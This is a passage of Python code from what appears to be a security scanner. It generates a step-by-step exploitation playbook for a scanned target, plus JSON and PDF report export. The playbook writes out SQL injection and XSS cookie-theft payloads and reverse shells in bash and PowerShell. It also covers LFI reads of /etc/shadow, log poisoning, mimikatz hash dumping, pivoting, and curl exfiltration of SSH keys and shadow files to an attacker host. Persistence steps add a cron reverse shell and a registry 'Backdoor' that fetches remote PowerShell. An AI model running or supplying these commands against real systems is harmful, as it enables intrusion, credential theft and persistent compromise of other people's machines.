                445: {'service': 'SMB', 'recon_cmds': 'nmap -p 445 --script smb-enum-shares,smb-os-discovery,smb-vuln-ms17-010 -sV <target>', 'tools': 'smbclient, smbmap, Impacket (smbexec.py, psexec.py), CrackMapExec, enum4linux'},
                993: {'service': 'IMAPS', 'recon_cmds': 'nmap -p 993 --script imap-capabilities,ssl-enum-ciphers -sV <target>', 'tools': 'Hydra, openssl s_client for manual connection'},
                995: {'service': 'POP3S', 'recon_cmds': 'nmap -p 995 --script pop3-capabilities,ssl-enum-ciphers -sV <target>', 'tools': 'Hydra, openssl s_client for manual connection'},
                1433: {'service': 'MSSQL', 'recon_cmds': 'nmap -p 1433 --script ms-sql-info,ms-sql-empty-password -sV <target>', 'tools': 'sqsh, Impacket mssqlclient.py, Hydra'},
                1521: {'service': 'Oracle DB', 'recon_cmds': 'nmap -p 1521 --script oracle-sid-brute,oracle-tns-version -sV <target>', 'tools': 'odat.py for Oracle assessment, sqlplus'},
                2049: {'service': 'NFS', 'recon_cmds': 'nmap -p 2049 --script nfs-ls,nfs-statfs,nfs-showmount -sV <target>', 'tools': 'showmount -e <target>, mount -t nfs'},
                3306: {'service': 'MySQL', 'recon_cmds': 'nmap -p 3306 --script mysql-empty-password,mysql-users,mysql-vuln-cve2012-2122 -sV <target>', 'tools': 'mysql CLI, Hydra, Wireshark for MySQL query capture'},
                3389: {'service': 'RDP', 'recon_cmds': 'nmap -p 3389 --script rdp-enum-encryption,rdp-vuln-ms12-020 -sV <target>', 'tools': 'xfreerdp, Remmina, Crowbar for bruteforce, BlueKeep RDP checker'},
                5432: {'service': 'PostgreSQL', 'recon_cmds': 'nmap -p 5432 --script pgsql-brute -sV <target>', 'tools': 'psql CLI, Hydra, Wireshark for query capture'},
                5900: {'service': 'VNC', 'recon_cmds': 'nmap -p 5900 --script vnc-info,vnc-title -sV <target>', 'tools': 'vncviewer, Hydra'},
                6379: {'service': 'Redis', 'recon_cmds': 'nmap -p 6379 --script redis-info -sV <target>', 'tools': 'redis-cli, Hydra'},
                8080: {'service': 'HTTP-Alt', 'recon_cmds': 'nmap -p 8080 --script http-enum,http-headers,http-methods -sV <target>', 'tools': 'curl, gobuster/ffuf, whatweb, nikto, Wireshark'},
                8443: {'service': 'HTTPS-Alt', 'recon_cmds': 'nmap -p 8443 --script http-enum,http-headers,http-methods,ssl-enum-ciphers -sV <target>', 'tools': 'curl, gobuster/ffuf, whatweb, nikto, testssl.sh, Wireshark'},
                9000: {'service': 'HTTP-Alt2', 'recon_cmds': 'nmap -p 9000 --script http-enum,http-headers -sV <target>', 'tools': 'curl, whatweb'},
                9090: {'service': 'HTTP-Alt3', 'recon_cmds': 'nmap -p 9090 --script http-enum,http-headers -sV <target>', 'tools': 'curl, whatweb'},
                27017: {'service': 'MongoDB', 'recon_cmds': 'nmap -p 27017 --script mongodb-databases -sV <target>', 'tools': 'mongo CLI, NoSQLMap, Hydra'},
            }

            for port in ports:
                info = port_recon_tools.get(port, {})
                service = info.get('service', 'Unknown')
                md.append(f"### Port {port} — {service}")
                if info:
                    md.append(f"- **Nmap deep scan**: `{info['recon_cmds']}`")
                    md.append(f"- **Manual banner grab**: `echo | ncat {target_domain} {port}` or `curl -sI http://{target_domain}:{port}` (for HTTP ports)")
                    md.append(f"- **Recommended tools**: {info['tools']}")
                else:
                    md.append(f"- **Nmap deep scan**: `nmap -p {port} -sV -sC {target_domain}`")
                    md.append(f"- **Manual banner grab**: `echo | ncat {target_domain} {port}`")
                md.append("")

            md.append("**Step-by-step for all ports:**")
            md.append("")
            md.append("1. Run comprehensive nmap across all open ports:")
            md.append("   ```bash")
            md.append(f"   nmap -p {','.join(str(p) for p in ports)} -sV -sC -O --reason {target_domain} -oN full_port_scan.txt")
            md.append("   ```")
            md.append("")
            md.append("2. Capture service banners with ncat:")
            md.append("   ```bash")
            md.append(f"   for port in {','.join(str(p) for p in ports)}; do echo \"=== Port $port ===\"; echo | ncat -w 3 {target_domain} $port 2>&1; done")
            md.append("   ```")
            md.append("")
            md.append("3. Capture and analyse traffic with Wireshark:")
            md.append("   ```bash")
            md.append(f"   sudo tcpdump -i eth0 -s 0 -w port_scan.pcap host {target_domain}")
            md.append("   # Open in Wireshark, use Statistics → Endpoints to see all services")
            md.append("   # Filter: tcp.port == <port_number> to isolate specific service traffic")
            md.append("   ```")
            md.append("")

        # ------------------------------------------------------------------
        # 5. Source Code Analysis (Secrets & Comments)
        # ------------------------------------------------------------------
        secrets = (discovery.get('source_analysis') or {}).get('secrets', []) or []
        comments = (discovery.get('source_analysis') or {}).get('comments', []) or []
        if not isinstance(secrets, list):
            secrets = []
        if not isinstance(comments, list):
            comments = []
        secrets = [s for s in secrets if isinstance(s, dict)]
        comments = [c for c in comments if isinstance(c, (dict, str))]
        if secrets or comments:
            md.append("## 5. Source Code Analysis")
            if secrets:
                md.append("### Discovered Secrets")
                md.append("Potential secrets were found in JavaScript/CSS files. Follow these steps:")
                for secret in secrets[:10]:
                    md.append(f"- **Type**: `{secret.get('type')}`")
                    md.append(f"  - **File**: `{secret.get('file')}`")
                    md.append(f"  - **Value**: `{secret.get('value')}`")
                    md.append(f"  - **Context**: `{secret.get('snippet')}`")
                if len(secrets) > 10:
                    md.append(f"- ... and {len(secrets)-10} more secrets.")
                md.append("")
                md.append("**Step-by-step:**")
                md.append("")
                md.append("1. **Fetch the full file** with curl and grep for secrets:")
                md.append("   ```bash")
                md.append(f"   curl -s \"{(secrets[0].get('file', target) if isinstance(secrets[0], dict) else target)}\" | grep -Eoi '(api[Kk]ey|[Aa]ccess[Kk]ey|[Ss]ecret|[Tt]oken|password|auth|jwt|bearer)' | sort -u")
                md.append("   ```")
                md.append("")
                md.append("2. **Decode base64-encoded secrets** if found:")
                md.append("   ```bash")
                md.append('   echo "base64_encoded_string" | base64 -d')
                md.append("   ```")
                md.append("")
                md.append("3. **Validate API keys** with targeted requests:")
                md.append("   ```bash")
                md.append(f"   # For Google/Firebase API keys:")
                md.append(f"   curl -s \"https://firebaseremoteconfig.googleapis.com/v1/projects/0/namespaces/0:fetch?key=AIzaSy...\"")
                md.append(f"   # For AWS keys - use AWS CLI:")
                md.append("   aws sts get-caller-identity --access-key AKIA... --secret-key ...")
                md.append("   ```")
                md.append("")
                md.append("4. **Check secrets against known services** with Postman or custom scripts")
                md.append("")
                md.append("5. **Use Wireshark** to check if secrets are transmitted in cleartext:")
                md.append("   ```bash")
                md.append(f"   sudo tcpdump -i eth0 -w secrets_capture.pcap host {target_domain}")
                md.append('   # In Wireshark, search for: apiKey, secret, token, password')
                md.append("   ```")
                md.append("")

            if comments:
                md.append("### Interesting Source Code Comments")
                md.append("The following comments may reveal sensitive functionality or debug endpoints:")
                for comment in comments[:10]:
                    if isinstance(comment, dict):
                        md.append(f"- **Type**: `{comment.get('type')}`")
                        md.append(f"  - **File**: `{comment.get('file')}`")
                        md.append(f"  - **Text**: `{comment.get('text')}`")
                    else:
                        md.append(f"- `{comment}`")
                if len(comments) > 10:
                    md.append(f"- ... and {len(comments)-10} more comments.")
                md.append("")
                md.append("**Step-by-step:**")
                md.append("")
                md.append("1. **Fetch and extract comments** from the source file:")
                md.append("   ```bash")
                _cf = (comments[0].get('file', target) if isinstance(comments[0], dict) else target)
                md.append(f"   curl -s \"{_cf}\" | grep -E '(TODO|FIXME|HACK|BUG|XXX|NOTE|REVIEW|OPTIMIZE|CHANGE)'")
                md.append("   ```")
                md.append("")
                md.append("2. **Probe discovered paths** from comments with curl:")
                md.append("   ```bash")
                md.append(f"   # For any URL-like paths in comments, probe them:")
                md.append("   curl -s -o /dev/null -w \"%{{http_code}}\" \"http://{target_domain}/discovered/path\"")
                md.append("   ```")
                md.append("")

        # ------------------------------------------------------------------
        # 6. Vulnerability Exploitation
        # ------------------------------------------------------------------
        critical_vulns = [v for v in (vulns or []) if isinstance(v, dict) and v.get('severity') == 'CRITICAL']
        high_vulns = [v for v in (vulns or []) if isinstance(v, dict) and v.get('severity') == 'HIGH']

        if critical_vulns or high_vulns:
            md.append("## 6. Vulnerability Exploitation")
            for vuln in critical_vulns + high_vulns:
                if not isinstance(vuln, dict):
                    continue
                vtype = vuln.get('type', '') or ''
                url = vuln.get('url', '')
                md.append(f"### {vtype} at `{url}`")
                md.append("")

                if 'SQL Injection' in vtype or 'SQLi' in vtype:
                    md.append("1. **Automated extraction with sqlmap**:")
                    md.append("   ```bash")
                    md.append(f"   sqlmap -u \"{url}\" --dbs --batch --random-agent --level 3 --risk 2")
                    md.append(f"   sqlmap -u \"{url}\" -D <dbname> -T <table> --dump --batch")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **Manual verification with curl**:")
                    md.append("   ```bash")
                    md.append(f"   curl -s \"{url}' OR '1'='1\" | head -50")
                    md.append(f"   curl -s \"{url}' UNION SELECT 1,2,3,database(),5,6,7,8-- -\" | head -50")
                    md.append("   ```")
                    md.append("")
                    md.append("3. **Capture DB response in Wireshark** to analyse query structure:")
                    md.append("   ```bash")
                    md.append(f"   sudo tcpdump -i eth0 -w sqli_capture.pcap host {target_domain}")
                    md.append("   # Filter: tcp.port == 80 || tcp.port == 443")
                    md.append("   # Look for SQL error messages in the response payload")
                    md.append("   ```")
                    md.append("")

                elif 'XSS' in vtype or 'Cross-Site' in vtype or 'Cross Site' in vtype:
                    md.append("1. **Set up a listener with ncat**:")
                    md.append("   ```bash")
                    md.append("   ncat -lnvp 8080")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **Inject XSS payload** into the vulnerable parameter:")
                    md.append("   ```bash")
                    md.append(f"   curl -s \"{url}<script>new Image().src='http://YOUR_IP:8080/steal?c='+document.cookie</script>\"")
                    md.append("   ```")
                    md.append("")
                    md.append("3. **Advanced: BeEF hook** for persistent browser control:")
                    md.append("   ```bash")
                    md.append("   # Inject: <script src='http://YOUR_IP:3000/hook.js'></script>")
                    md.append("   # Then launch BeEF: beef-xss")
                    md.append("   ```")
                    md.append("")
                    md.append("4. **Capture traffic with Wireshark** (watch for the XSS callback):")
                    md.append("   ```bash")
                    md.append("   sudo tcpdump -i eth0 -w xss_callback.pcap src port 8080")
                    md.append("   # Open in Wireshark to inspect stolen cookie data")
                    md.append("   ```")

                elif 'Command Injection' in vtype or 'RCE' in vtype:
                    md.append("1. **Set up a reverse shell listener with ncat**:")
                    md.append("   ```bash")
                    md.append("   ncat -lnvp 4444")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **Test for command injection with time-based payload**:")
                    md.append("   ```bash")
                    md.append(f"   curl -s \"{url}; sleep 5\"")
                    md.append("   ```")
                    md.append("")
                    md.append("3. **Inject reverse shell**:")
                    md.append("   ```bash")
                    md.append(f"   # Linux target:")
                    md.append(f"   curl -s \"{url}; bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'\"")
                    md.append(f"   # Windows target:")
                    pwsh_cmd = "$c=New-Object System.Net.Sockets.TCPClient('YOUR_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb + 'PS ' + (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()"
                    md.append(f'   curl -s "{url}& powershell -NoP -NonI -W Hidden -Exec Bypass -Command "{pwsh_cmd}"')
                    md.append("   ```")
                    md.append("")
                    md.append("4. **Capture the payload traffic with Wireshark**:")
                    md.append("   ```bash")
                    md.append(f"   sudo tcpdump -i eth0 -w rce_traffic.pcap host {target_domain}")
                    md.append("   ```")
                    md.append("")

                elif 'Authentication Bypass' in vtype:
                    md.append("1. **Try common bypass payloads with curl**:")
                    md.append("   ```bash")
                    md.append(f"   curl -s \"{url}\" -d \"username=admin' OR '1'='1&password=admin' OR '1'='1\"")
                    md.append(f"   curl -s \"{url}\" -d \"username=admin&password=' OR '1'='1\"")
                    md.append(f"   curl -s \"{url}\" -d \"username=' OR 1=1-- -&password=\"")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **Try default credentials**:")
                    md.append("   ```bash")
                    md.append(f"   # Common combinations:")
                    md.append("   for c in admin:admin admin:password root:root admin:123456; do")
                    md.append(f"     curl -s -o /dev/null -w \"%{{http_code}}\" -d \"username=$(echo $c | cut -d: -f1)&password=$(echo $c | cut -d: -f2)\" \"{url}\"")
                    md.append("     echo \" -> $c\"")
                    md.append("   done")
                    md.append("   ```")
                    md.append("")
                    md.append("3. **Burp Suite Intruder** with combined username/password wordlists")
                    md.append("")

                elif 'SSRF' in vtype:
                    md.append("1. **Test cloud metadata endpoints**:")
                    md.append("   ```bash")
                    md.append(f"   curl -s \"{url}?url=http://169.254.169.254/latest/meta-data/\"")
                    md.append(f"   curl -s \"{url}?url=http://metadata.google.internal/computeMetadata/v1/\"")
                    md.append(f"   curl -s \"{url}?url=http://100.100.100.200/latest/meta-data/\"")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **Port scan internal network via the SSRF**:")
                    md.append("   ```bash")
                    md.append(f"   for port in 22 80 443 3306 6379 9200 27017; do")
                    md.append(f"     curl -s -o /dev/null -w \"%{{http_code}}\" \"{url}?url=http://127.0.0.1:$port\"")
                    md.append("     echo \" -> port $port\"")
                    md.append("   done")
                    md.append("   ```")
                    md.append("")
                    md.append("3. **Capture the SSRF requests with Wireshark** to see where the server reaches:")
                    md.append("   ```bash")
                    md.append(f"   sudo tcpdump -i eth0 -w ssrf_traffic.pcap host {target_domain}")
                    md.append("   ```")
                    md.append("")

                elif 'File Inclusion' in vtype or 'LFI' in vtype or 'Path Traversal' in vtype:
                    md.append("1. **Read sensitive files via LFI**:")
                    md.append("   ```bash")
                    md.append(f"   curl -s \"{url}../../../../etc/passwd\"")
                    md.append(f"   curl -s \"{url}../../../../etc/shadow\"")
                    md.append(f"   curl -s \"{url}../../../../proc/self/environ\"")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **PHP wrapper for source code disclosure** (if PHP detected):")
                    md.append("   ```bash")
                    md.append(f"   curl -s \"{url}php://filter/convert.base64-encode/resource=index.php\" | base64 -d")
                    md.append("   ```")
                    md.append("")
                    md.append("3. **Log poisoning for RCE (Apache/Nginx)**:")
                    md.append("   ```bash")
                    md.append(f"   # Inject PHP in User-Agent, then include the log file")
                    md.append("   curl -s -A '<?php system($_GET[\"cmd\"]); ?>' \"http://{target_domain}/\"")
                    md.append(f"   curl -s \"{url}../../../../var/log/apache2/access.log&cmd=id\"")
                    md.append("   ```")
                    md.append("")

                elif 'Directory Listing' in vtype:
                    md.append("1. **Browse the exposed directory** and download sensitive files:")
                    md.append("   ```bash")
                    md.append(f"   curl -s \"{url}\"")
                    md.append(f"   wget -r -np -nH --cut-dirs=1 -R index.html \"{url}\"")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **Look for specific sensitive files**:")
                    md.append("   ```bash")
                    md.append(f"   for f in .env .git/config config.php backup.sql wp-config.php dump.sql appsettings.json; do")
                    md.append(f'     curl -s -o /dev/null -w "%{{http_code}}" "{url}$f" && echo " -> $f"')
                    md.append("   done")
                    md.append("   ```")
                    md.append("")

                elif 'Missing Security Headers' in vtype:
                    md.append("1. **Check current security headers**:")
                    md.append("   ```bash")
                    md.append(f"   curl -sI \"{url}\" | grep -iE '^X-|^Content-Security|^Strict-Transport|^Referrer-Policy'")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **Test clickjacking vulnerability**:")
                    md.append("   ```bash")
                    md.append(f"   # Create an HTML file with an iframe and open in browser:")
                    md.append("   echo '<html><body><iframe src=\"{url}\" width=500 height=500></iframe></body></html>' > clickjack_test.html")
                    md.append("   ```")
                    md.append("")

                else:
                    md.append("1. **Research CVEs** for this vulnerability type on MITRE/NVD:")
                    md.append("   ```bash")
                    md.append(f"   searchsploit {vtype}")
                    md.append(f"   curl -s \"https://cve.circl.lu/api/cve/search/{vtype.replace(' ', '%20')}\" | jq")
                    md.append("   ```")
                    md.append("")
                    md.append("2. **Manual verification**:")
                    md.append("   ```bash")
                    md.append(f"   curl -s -I \"{url}\"")
                    md.append(f"   curl -s \"{url}\" | head -100")
                    md.append("   ```")
                    md.append("")
                    md.append("3. **Capture traffic with Wireshark** for detailed analysis:")
                    md.append("   ```bash")
                    md.append(f"   sudo tcpdump -i eth0 -w vuln_capture.pcap host {target_domain}")
                    md.append("   ```")
                    md.append("")

        # ------------------------------------------------------------------
        # 7. Post-Exploitation
        # ------------------------------------------------------------------
        md.append("## 7. Post-Exploitation (If Access is Gained)")
        md.append("Once initial access is achieved, follow this checklist in order:")
        md.append("")

        md.append("### 7.1 Stabilise Your Shell")
        md.append("1. If you have a raw ncat shell, upgrade to a proper TTY:")
        md.append("   ```bash")
        md.append("   python3 -c 'import pty;pty.spawn(\"/bin/bash\")'")
        md.append("   export TERM=xterm")
        md.append("   # Background with Ctrl+Z, then:")
        md.append("   stty raw -echo; fg")
        md.append("   ```")
        md.append("")
        md.append("2. If you lost your shell, set up a more reliable listener:")
        md.append("   ```bash")
        md.append("   # Listener with ncat that reconnects:")
        md.append("   while true; do ncat -lnvp 4444; done")
        md.append("   # Or use tmux/screen to keep it alive")
        md.append("   ```")
        md.append("")

        md.append("### 7.2 System Enumeration")
        md.append("1. **Identify user and privileges**:")
        md.append("   ```bash")
        md.append("   id && whoami")
        md.append("   sudo -l  # List sudo permissions")
        md.append("   cat /etc/passwd | grep -E '/bin/.*sh'")  
        md.append("   ```")
        md.append("")
        md.append("2. **Upload and run automated privilege escalation tools**:")
        md.append("   ```bash")
        md.append("   # Start HTTP server on attacker: python3 -m http.server 8080")
        md.append("   # On target (Linux):")
        md.append("   wget http://YOUR_IP:8080/LinPEAS.sh && chmod +x LinPEAS.sh && ./LinPEAS.sh")
        md.append("   # On target (Windows):")
        md.append("   certutil -urlcache -f http://YOUR_IP:8080/WinPEAS.exe WinPEAS.exe && WinPEAS.exe")
        md.append("   ```")
        md.append("")
        md.append("3. **Dump password hashes**:")
        md.append("   ```bash")
        md.append("   # Linux:")
        md.append("   cat /etc/shadow | grep -v ':\\*:' | grep -v ':!'")
        md.append("   # Windows (requires admin):")
        md.append("   mimikatz \"privilege::debug\" \"sekurlsa::logonpasswords\" exit")
        md.append("   # Or use Impacket secretsdump remotely:")
        md.append("   impacket-secretsdump DOMAIN/USER:PASS@TARGET")
        md.append("   ```")
        md.append("")
        md.append("4. **Capture network traffic for lateral movement**:")
        md.append("   ```bash")
        md.append("   # On the compromised machine, capture local traffic with tcpdump:")
        md.append("   sudo tcpdump -i eth0 -w pivot_capture.pcap")
        md.append("   # Exfil the pcap to your attacker machine and open in Wireshark")
        md.append("   # Look for: SSH keys, FTP/smtp passwords, HTTP cookies, SMB shares")
        md.append("   ```")
        md.append("")

        md.append("### 7.3 Lateral Movement & Pivoting")
        md.append("1. **Enumerate internal network**:")
        md.append("   ```bash")
        md.append("   ip addr; ip route; cat /etc/hosts")
        md.append("   # Scan internal subnet:")
        md.append("   for i in $(seq 1 254); do ping -c 1 -W 1 10.0.0.$i &>/dev/null && echo \"10.0.0.$i is up\"; done")
        md.append("   # Quick port scan on discovered hosts using ncat:")
        md.append("   for port in 22 80 443 445 3306 3389 6379 8080; do echo | ncat -w 1 10.0.0.1 $port 2>&1; done")
        md.append("   ```")
        md.append("")
        md.append("2. **Pivot using chisel/proxychains**:")
        md.append("   ```bash")
        md.append("   # On attacker: ./chisel server -p 8000 --reverse")
        md.append("   # On target: ./chisel client ATTACKER_IP:8000 R:1080:socks")
        md.append("   # Then use proxychains: proxychains nmap -sT -sV 10.0.0.0/24")
        md.append("   ```")
        md.append("")
        md.append("3. **Extract SSH keys and private credentials**:")
        md.append("   ```bash")
        md.append("   find /home -name \"id_rsa\" -o -name \"id_ed25519\" 2>/dev/null")
        md.append("   find /root -name \"id_rsa\" -o -name \"id_ed25519\" 2>/dev/null")
        md.append("   # Use discovered keys: ssh -i id_rsa user@internal_host")
        md.append("   ```")
        md.append("")

        md.append("### 7.4 Data Exfiltration")
        md.append("1. **Stage data for exfiltration**:")
        md.append("   ```bash")
        md.append("   # Compress sensitive data:")
        md.append("   tar czf exfil.tar.gz /var/www/html /etc/shadow /etc/passwd ~/.ssh")
        md.append("   ```")
        md.append("")
        md.append("2. **Exfiltrate via various channels**:")
        md.append("   ```bash")
        md.append("   # HTTP exfil (start listener on attacker: nc -lnvp 8080 > received.tar.gz)")
        md.append("   curl --data-binary @exfil.tar.gz http://YOUR_IP:8080/")
        md.append("")
        md.append("   # DNS exfil (use dnscat2 on attacker:")
        md.append("   # Server: ruby dnscat2.rb --dns host=0.0.0.0,port=53")
        md.append("   # Client: ./dnscat2-client TARGET_IP")
        md.append("   ```")
        md.append("")
        md.append("3. **Monitor exfil traffic with Wireshark**:")
        md.append("   ```bash")
        md.append("   # On attacker machine, capture incoming data:")
        md.append("   sudo tcpdump -i eth0 -w exfil_capture.pcap port 8080")
        md.append("   # Verify data integrity: sha256sum received.tar.gz")
        md.append("   ```")
        md.append("")

        md.append("### 7.5 Persistence (Red Team Only)")
        md.append("1. **Linux persistence via cron + SSH keys**:")
        md.append("   ```bash")
        md.append("   # Add SSH key:")
        md.append("   echo \"ATTACKER_PUB_KEY\" >> ~/.ssh/authorized_keys")
        md.append("   # Cron reverse shell:")
        md.append("   (crontab -l 2>/dev/null; echo '*/5 * * * * bash -c \"bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\"') | crontab -")
        md.append("   ```")
        md.append("")
        md.append("2. **Windows persistence**:")
        md.append("   ```bash")
        md.append("   # Scheduled task:")
        md.append('   schtasks /create /tn \"Updater\" /tr \"powershell -c iex(iwr http://YOUR_IP/ps1)\" /sc minute /mo 5')
        md.append("   # Registry run key:")
        md.append('   reg add \"HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v Backdoor /t REG_SZ /d \"powershell -c iex(iwr http://YOUR_IP/ps1)\"')
        md.append("   ```")
        md.append("")

        return "\n".join(md)

    def export_to_json(self, results: Dict[str, Any], filename: str) -> None:
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(mask_paths_deep(results), f, indent=2, default=str)

    def generate_pdf_report(self, results: Dict[str, Any], filename: str) -> bool:
        """Generate a PDF report from scan results using reportlab."""
        results = mask_paths_deep(results)
        try:
            from reportlab.lib.pagesizes import A4
            from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
            from reportlab.lib.units import inch, mm
            from reportlab.lib.colors import HexColor, black, red, orange, yellow, green
            from reportlab.platypus import SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle, PageBreak
            from reportlab.lib import colors

            doc = SimpleDocTemplate(filename, pagesize=A4, topMargin=20*mm, bottomMargin=20*mm)
            styles = getSampleStyleSheet()
            story = []

            title_style = ParagraphStyle('CustomTitle', parent=styles['Title'], fontSize=24, spaceAfter=12)
            heading1 = ParagraphStyle('H1', parent=styles['Heading1'], fontSize=16, spaceBefore=12, spaceAfter=6)
            heading2 = ParagraphStyle('H2', parent=styles['Heading2'], fontSize=12, spaceBefore=8, spaceAfter=4)

            story.append(Paragraph("Athena Security Audit Report", title_style))
            story.append(Paragraph(f"Target: {results.get('target', 'Unknown')}", styles['Normal']))
            story.append(Paragraph(f"Date: {results.get('timestamp', datetime.now().isoformat())}", styles['Normal']))
            story.append(Spacer(1, 12))

            audit = results.get('athena_security_audit', results)
            summary = audit.get('audit_summary', {})
            story.append(Paragraph("Executive Summary", heading1))
            exec_summary = audit.get('executive_summary', {})
            story.append(Paragraph(f"Overview: {exec_summary.get('overview', 'No overview')}", styles['Normal']))
            story.append(Paragraph(f"Risk Rating: {summary.get('risk_rating', 'N/A')}", styles['Normal']))

            sev = summary.get('severity_breakdown', {})
            sev_data = [['Severity', 'Count']]
            sev_data.append(['Critical', str(sev.get('critical', 0))])
            sev_data.append(['High', str(sev.get('high', 0))])
            sev_data.append(['Medium', str(sev.get('medium', 0))])
            if sev.get('low'):
                sev_data.append(['Low', str(sev.get('low', 0))])
            sev_table = Table(sev_data, colWidths=[3*inch, 2*inch])
            sev_table.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (-1, 0), colors.grey),
                ('TEXTCOLOR', (0, 0), (-1, 0), colors.whitesmoke),
                ('ALIGN', (0, 0), (-1, -1), 'CENTER'),
                ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
                ('BOTTOMPADDING', (0, 0), (-1, 0), 12),
                ('BACKGROUND', (0, 1), (0, 1), HexColor('#ff4444')),
                ('BACKGROUND', (0, 2), (0, 2), HexColor('#ff8800')),
                ('BACKGROUND', (0, 3), (0, 3), HexColor('#ffbb33')),
            ]))
            story.append(sev_table)
            story.append(Spacer(1, 12))

            vulns = audit.get('detailed_analysis', {})
            if vulns:
                story.append(Paragraph("Vulnerability Details", heading1))
                for vtype, vinfo in vulns.items():
                    story.append(Paragraph(f"{vtype} ({vinfo.get('severity', 'N/A')})", heading2))
                    story.append(Paragraph(f"Description: {vinfo.get('description', '')}", styles['Normal']))
                    assets = vinfo.get('assets_affected', [])
                    if assets:
                        story.append(Paragraph(f"Affected assets: {', '.join(assets[:5])}", styles['Normal']))
                    story.append(Paragraph("How an attacker compromises this:", styles['Normal']))
                    for i, tech in enumerate(vinfo.get('attack_techniques', []), 1):
                        story.append(Paragraph(f"{i}. {tech}", styles['Normal']))
                    if vinfo.get('attacker_gains'):
                        story.append(Paragraph(f"Attacker gains: {vinfo['attacker_gains']}", styles['Normal']))
                    if vinfo.get('tools'):
                        story.append(Paragraph(f"Tools: {', '.join(vinfo['tools'])}", styles['Normal']))
                    story.append(Spacer(1, 6))

            recs = audit.get('remediation_recommendations', [])
            if recs:
                story.append(Paragraph("Remediation Recommendations", heading1))
                rec_data = [['Issue', 'Severity', 'Timeline']]
                for r in recs:
                    rec_data.append([r.get('issue', ''), r.get('severity', ''), r.get('timeline', '')])
                rec_table = Table(rec_data, colWidths=[2.5*inch, 1.5*inch, 1.5*inch])
                rec_table.setStyle(TableStyle([
                    ('BACKGROUND', (0, 0), (-1, 0), colors.grey),
                    ('TEXTCOLOR', (0, 0), (-1, 0), colors.whitesmoke),
                    ('ALIGN', (0, 0), (-1, -1), 'CENTER'),
                    ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
                    ('FONTSIZE', (0, 0), (-1, -1), 9),
                    ('BOTTOMPADDING', (0, 0), (-1, 0), 8),
                ]))
                story.append(rec_table)

            doc.build(story)
            return True
        except ImportError:
            self.logger.warning("reportlab not installed. Install with: pip install reportlab")
            return False
        except Exception as e:
            self.logger.error("PDF generation failed: %s", e)
            return False